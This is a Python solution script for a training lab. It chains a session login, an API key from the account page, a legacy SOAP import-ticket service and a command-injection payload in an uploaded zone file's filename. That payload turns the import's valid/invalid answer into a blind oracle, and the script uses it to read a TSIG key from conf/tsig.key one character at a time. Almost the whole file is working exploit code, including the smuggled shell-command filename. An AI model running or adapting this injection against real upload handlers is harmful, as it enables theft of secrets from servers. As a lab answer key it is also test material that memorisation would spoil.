#!/usr/bin/env python3
"""Lab 45 solution: read zone-api-01's TSIG key through zone imports, one valid/invalid answer at a time.

    python3 solve.py [--url http://127.0.0.1:8480]

The chain: the Automation API's zone import answers 428 and names the legacy ZoneTickets SOAP service; its WSDL
issues an import ticket; with the ticket, the uploaded zone file's *name* reaches a BusyBox ash command line whose
exit status is the only answer (valid true/false). A `case` on one character of conf/tsig.key turns that answer
into a yes/no question; 12 characters x 4 questions read the key, and the TSIG check proves it.
Python standard library only.
"""
import argparse
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
import uuid
from xml.sax.saxutils import escape

ZONE = "fra1.nexaops.internal"
HEX = "0123456789abcdef"
ZONE_FILE = (f"$ORIGIN {ZONE}.\n$TTL 3600\n@ IN SOA ns1.nexaops.internal. hostmaster.nexaops.internal. "
             "2026120301 3600 600 604800 300\n@ IN NS ns1.nexaops.internal.\napp-02 IN A 172.30.40.34\n").encode()
WSSE = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"


def fail(message):
    print(f"[-] {message}")
    sys.exit(1)


def sign_in(base, username, password):
    """A browser session: the login form (with its CSRF token), then the API key from My account."""
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    page = opener.open(f"{base}/login", timeout=30).read().decode()
    token = re.search(r'name="csrf_token"\s+value="([^"]+)"', page) or re.search(r'value="([^"]+)"\s+name="csrf_token"', page)
    if not token:
        fail(f"no sign-in form at {base}/login")
    form = urllib.parse.urlencode({"username": username, "password": password, "csrf_token": token.group(1)}).encode()
    opener.open(f"{base}/login", data=form, timeout=30)
    account = opener.open(f"{base}/account", timeout=30).read().decode()
    key = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', account)
    if not key:
        fail(f"could not sign in as {username}")
    return key.group(1)


def send(method, url, body=None, headers=None):
    req = urllib.request.Request(url, data=body, method=method, headers=headers or {})
    try:
        with urllib.request.urlopen(req, timeout=60) as response:
            return response.status, response.read().decode()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode()


class ZoneImport:
    def __init__(self, base, key):
        self.base, self.key, self.ticket = base, key, ""

    def upload(self, name, data=ZONE_FILE):
        boundary = uuid.uuid4().hex
        quoted = name.replace('"', "%22")          # as browsers, curl and requests encode a quote in a file name
        body = (f'--{boundary}\r\nContent-Disposition: form-data; name="zonefile"; filename="{quoted}"\r\n'
                f"Content-Type: text/plain\r\n\r\n").encode() + data + f"\r\n--{boundary}--\r\n".encode()
        headers = {"Authorization": f"Bearer {self.key}", "Content-Type": f"multipart/form-data; boundary={boundary}"}
        if self.ticket:
            headers["X-Zone-Ticket"] = self.ticket
        status, text = send("POST", f"{self.base}/api/v2/dns/zones/{ZONE}/imports", body, headers)
        return status, json.loads(text or "{}")

    def ask(self, position, chars):
        """Is character `position` of conf/tsig.key one of `chars`? The exit status of the case is the answer."""
        name = f'x.zone";case $(cd conf&&cut -c{position} tsig.key) in [{chars}]) exit 0;; *) exit 1;; esac;#.zone'
        status, result = self.upload(name)
        if status != 200:
            fail(f"the import refused the file name ({status}): {result.get('error', {}).get('message', result)}")
        return result["valid"]


def issue_ticket(base, key):
    status, wsdl = send("GET", f"{base}/soap/ZoneTickets?wsdl")
    namespace = re.search(r'targetNamespace="([^"]+)"', wsdl) if status == 200 else None
    if not namespace or "IssueImportTicket" not in wsdl:
        fail("no ZoneTickets WSDL")
    ns = namespace.group(1)
    envelope = (f'<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="{ns}"><s:Header>'
                f'<wsse:Security xmlns:wsse="{WSSE}"><wsse:UsernameToken><wsse:Username>marcus.chen</wsse:Username>'
                f"<wsse:Password>{escape(key)}</wsse:Password></wsse:UsernameToken></wsse:Security></s:Header>"
                f"<s:Body><t:IssueImportTicket><zone>{ZONE}</zone></t:IssueImportTicket></s:Body></s:Envelope>")
    status, text = send("POST", f"{base}/soap/ZoneTickets", envelope.encode(),
                        {"Content-Type": "text/xml; charset=utf-8", "SOAPAction": f'"{ns}/IssueImportTicket"'})
    ticket = re.search(r"<ticket>([^<]+)</ticket>", text)
    if status != 200 or not ticket:
        fail(f"IssueImportTicket failed ({status})")
    return ticket.group(1)


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL (default %(default)s)")
    base = parser.parse_args().url.rstrip("/")
    key = sign_in(base, "marcus.chen", os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026"))
    print("[+] signed in as marcus.chen, API key from My account")
    zones = ZoneImport(base, key)

    # 1. The way in: an import without a ticket names the service that issues them.
    status, refused = zones.upload("fra1-2026-12-03.zone")
    if status != 428:
        fail(f"expected 428 Precondition Required, got {status}")
    print(f"[+] 428: {refused['error']['message']}")

    # 2. The legacy SOAP service issues the ticket (valid 15 minutes for this zone).
    zones.ticket = issue_ticket(base, key)
    print(f"[+] IssueImportTicket({ZONE}) -> {zones.ticket}")

    # 3. A normal import works, and the answer is only valid/invalid.
    status, normal = zones.upload("fra1-2026-12-03.zone")
    if status != 200 or normal.get("valid") is not True:
        fail(f"a normal zone import failed ({status}): {normal}")
    if not zones.ask(1, HEX) or zones.ask(1, "xyz"):
        fail("the file name does not decide the answer (always-true / always-false questions)")
    print("[+] the file name decides the answer: valid = yes, invalid = no")

    # 4. Read the 12 hexadecimal characters of conf/tsig.key, halving the candidates each time.
    secret = ""
    for position in range(1, 13):
        candidates = HEX
        while len(candidates) > 1:
            half = candidates[: len(candidates) // 2]
            candidates = half if zones.ask(position, half) else candidates[len(half):]
        secret += candidates
        print(f"    tsig.key[{position:2d}] = {candidates}   ({secret})")

    # 5. Prove it with the Automation API's TSIG check.
    status, text = send("POST", f"{base}/api/v2/dns/zones/{ZONE}/tsig/verify", json.dumps({"key": secret}).encode(),
                        {"Authorization": f"Bearer {key}", "Content-Type": "application/json"})
    if status != 200 or not json.loads(text).get("valid"):
        fail(f"the TSIG check did not accept {secret} ({status}): {text}")
    print(f"[+] TSIG key of zone-api-01: {secret} (accepted by POST /api/v2/dns/zones/{ZONE}/tsig/verify)")


if __name__ == "__main__":
    main()
